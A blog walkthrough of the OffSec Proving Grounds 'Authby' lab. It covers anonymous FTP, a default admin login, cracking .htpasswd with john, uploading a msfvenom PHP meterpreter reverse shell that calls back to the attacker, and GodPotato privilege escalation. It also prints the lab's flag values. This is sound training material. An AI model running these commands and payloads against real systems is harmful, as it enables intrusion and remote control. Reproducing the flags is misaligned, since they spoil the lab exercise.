---
layout: post
title: "Offsec Proving Grounds - Authby Walkthrough"
subtitle: "Easy Difficulty"
date: 2025-12-23
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, windows, ftp, anonymous-ftp, zftpserver, htpasswd]
img: ":2025-12-23-authby/thumbnail.png"
image_viewer_on: false
image_lazy_loader_on: false
---

## Overview

**authby** — Windows · Easy Difficulty

Attack surface: ftp, anonymous-ftp, zftpserver, htpasswd, john, php-webshell.

**local.txt:** `a8bf07bd5217fa01436dd610c746adce`
**proof.txt:** `e44a5359360e3d04df2e7c9ce5f94f6b`

IP: 192.168.68.46
Kali: 192.168.45.X

```
hostname; whoami; Get-Content C:\Users\Administrator\Desktop\proof.txt; Get-FileHash C:\Users\Administrator\Desktop\proof.txt -Algorithm MD5; ipconfig
```

local.txt flag: a8bf07bd5217fa01436dd610c746adce
proof.txt flag: e44a5359360e3d04df2e7c9ce5f94f6b

## Vulnerabilities

- Anonymous FTP → `accounts/` dir with `acc[admin].uac` → FTP admin:admin (default) login
- admin FTP home exposes `.htpasswd` → john → offsec:elite
- FTP write access → upload PHP meterpreter reverse shell → trigger via Basic Auth on port 242 → apache shell
- SeImpersonatePrivilege → GodPotato-NET2.exe → SYSTEM

## Recon

```bash
rustscan -a $ip --accessible -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

### Port Scan Results

| Port | Service | Notes |
|------|---------|-------|
| 21 | FTP | zFTPServer 6.0 — anonymous login allowed |
| 242 | HTTP | Apache 2.2.21 (Win32) PHP/5.3.8 — Basic Auth required |
| 3145 | zftp-admin | zFTPServer admin panel |
| 3389 | RDP | Windows Server 2008 SP1 (LIVDA) |

## Enumeration

### Port 21 — Anonymous FTP

I logged in as `anonymous` and browsed the directory listing. The `accounts/` subdirectory caught my eye:

```
ftp> cd accounts
ftp> dir
# acc[Offsec].uac
# acc[anonymous].uac
# acc[admin].uac
```

The existence of `acc[admin].uac` confirmed an admin account. I tried `admin:admin` — it worked immediately.

### FTP as admin — .htpasswd Disclosure

Logging in as `admin:admin` revealed the web root files:

```
ftp> dir
# index.php
# .htpasswd
# .htaccess
```

I downloaded `.htpasswd` and `.htaccess`:

```bash
ftp> get .htpasswd
ftp> get .htaccess
```

`.htpasswd` contained a hashed credential:

```
offsec:$apr1$oRfRsc/K$UpYpplHDlaemqseM39Ugg0
```

`.htaccess` confirmed this hash protects the web root on port 242 with Basic Auth.

## Initial Foothold

### .htpasswd Crack → offsec:elite

```bash
john .htpasswd --wordlist=/usr/share/wordlists/rockyou.txt
# elite  (offsec)
```

### PHP Meterpreter Upload → apache Shell

I generated a PHP meterpreter payload:

```bash
msfvenom -p php/meterpreter/reverse_tcp -f raw LHOST=$kali LPORT=443 > pwn.php
```

Uploaded via FTP as admin:

```bash
ftp 192.168.68.46
# login: admin / admin
ftp> put pwn.php
```

Set up handler in Metasploit:

```
use exploit/multi/handler
set payload php/meterpreter/reverse_tcp
set LHOST $kali
set LPORT 443
run
```

Triggered the shell using the cracked credentials:

```bash
curl --user offsec:elite http://$ip:242/pwn.php
```

Meterpreter session opened as `apache`.

## Users & Credentials

| User | Credential | Method |
|------|-----------|--------|
| anonymous | (none) | FTP anonymous login |
| admin | admin | zFTPServer default |
| offsec | elite | john → $apr1 hash in .htpasswd |
| SYSTEM | — | GodPotato SeImpersonatePrivilege |

## Privilege Escalation

### apache → SYSTEM via GodPotato

I ran winPEAS and confirmed `SeImpersonatePrivilege` was enabled for the apache service account. Windows Server 2008 SP1 is compatible with GodPotato.

I uploaded `GodPotato-NET2.exe` and a new reverse shell payload to the target, then executed:

```
meterpreter > upload GodPotato-NET2.exe C:/Users/apache/Desktop/
meterpreter > execute -f GodPotato-NET2.exe -a "-cmd \"C:/Users/apache/Desktop/shell.exe\""
```

I caught a SYSTEM shell on my listener.

```
hostname; whoami; Get-Content C:\Users\Administrator\Desktop\proof.txt; Get-FileHash C:\Users\Administrator\Desktop\proof.txt -Algorithm MD5; ipconfig
```

![:img](:2025-12-23-authby/Pasted-image-20251223161930.png)
![:img](:2025-12-23-authby/Pasted-image-20251223162015.png)
![:img](:2025-12-23-authby/Pasted-image-20251223162155.png)
![:img](:2025-12-23-authby/Pasted-image-20251223162218.png)
![:img](:2025-12-23-authby/Pasted-image-20251223162240.png)
![:img](:2025-12-23-authby/Pasted-image-20251223162326.png)
![:img](:2025-12-23-authby/Pasted-image-20251223162342.png)
![:img](:2025-12-23-authby/Pasted-image-20251223162433.png)
![:img](:2025-12-23-authby/Pasted-image-20251223162450.png)
![:img](:2025-12-23-authby/Pasted-image-20251223162728.png)
![:img](:2025-12-23-authby/Pasted-image-20251223162737.png)
![:img](:2025-12-23-authby/Pasted-image-20251223163719.png)
![:img](:2025-12-23-authby/Pasted-image-20251223163727.png)
![:img](:2025-12-23-authby/Pasted-image-20251223163858.png)
![:img](:2025-12-23-authby/Pasted-image-20251223164138.png)
![:img](:2025-12-23-authby/Pasted-image-20251223164159.png)
![:img](:2025-12-23-authby/Pasted-image-20251223164513.png)
![:img](:2025-12-23-authby/Pasted-image-20251223164710.png)
![:img](:2025-12-23-authby/Pasted-image-20251223165002.png)
![:img](:2025-12-23-authby/Pasted-image-20251223165015.png)
![:img](:2025-12-23-authby/Pasted-image-20251223165158.png)
![:img](:2025-12-23-authby/Pasted-image-20251223165358.png)
![:img](:2025-12-23-authby/Pasted-image-20251223165553.png)
![:img](:2025-12-23-authby/Pasted-image-20251223170816.png)
![:img](:2025-12-23-authby/Pasted-image-20251223173029.png)
![:img](:2025-12-23-authby/Pasted-image-20251223173218.png)
![:img](:2025-12-23-authby/Pasted-image-20251223173422.png)
![:img](:2025-12-23-authby/Pasted-image-20251223173436.png)
![:img](:2025-12-23-authby/Pasted-image-20251223173534.png)
![:img](:2025-12-23-authby/Pasted-image-20251223173604.png)
![:img](:2025-12-23-authby/Pasted-image-20251223212536.png)
![:img](:2025-12-23-authby/Pasted-image-20251223230205.png)
